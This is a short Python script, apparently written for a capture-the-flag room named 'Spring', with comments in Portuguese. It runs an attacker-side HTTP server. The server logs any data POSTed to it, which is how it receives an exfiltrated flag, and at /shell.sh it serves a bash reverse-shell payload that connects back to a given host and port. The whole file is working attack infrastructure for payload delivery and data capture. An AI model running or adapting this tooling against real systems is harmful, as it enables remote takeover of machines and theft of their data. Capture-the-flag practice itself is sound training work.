#!/usr/bin/env python3
"""Recebe a flag por POST e serve o script de shell da sala Spring."""

import argparse
from http.server import BaseHTTPRequestHandler, HTTPServer


def main() -> None:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--bind", default="0.0.0.0", help="interface local do listener")
    parser.add_argument("--port", type=int, default=8765)
    parser.add_argument("--connect-host", required=True, help="IP VPN alcançável pela VM")
    parser.add_argument("--connect-port", type=int, default=8766)
    args = parser.parse_args()

    class Handler(BaseHTTPRequestHandler):
        def do_POST(self) -> None:
            size = int(self.headers.get("Content-Length", "0"))
            body = self.rfile.read(size)
            print(f"POST {self.path}: {body.decode('utf-8', 'replace')}", flush=True)
            self.send_response(200)
            self.end_headers()
            self.wfile.write(b"OK\n")

        def do_GET(self) -> None:
            if self.path != "/shell.sh":
                self.send_error(404)
                return
            script = (
                "#!/bin/bash\n"
                f"bash -i >& /dev/tcp/{args.connect_host}/{args.connect_port} 0>&1\n"
            ).encode("ascii")
            self.send_response(200)
            self.send_header("Content-Type", "text/plain")
            self.send_header("Content-Length", str(len(script)))
            self.end_headers()
            self.wfile.write(script)

    print(f"Ouvindo em {args.bind}:{args.port}", flush=True)
    HTTPServer((args.bind, args.port), Handler).serve_forever()


if __name__ == "__main__":
    main()
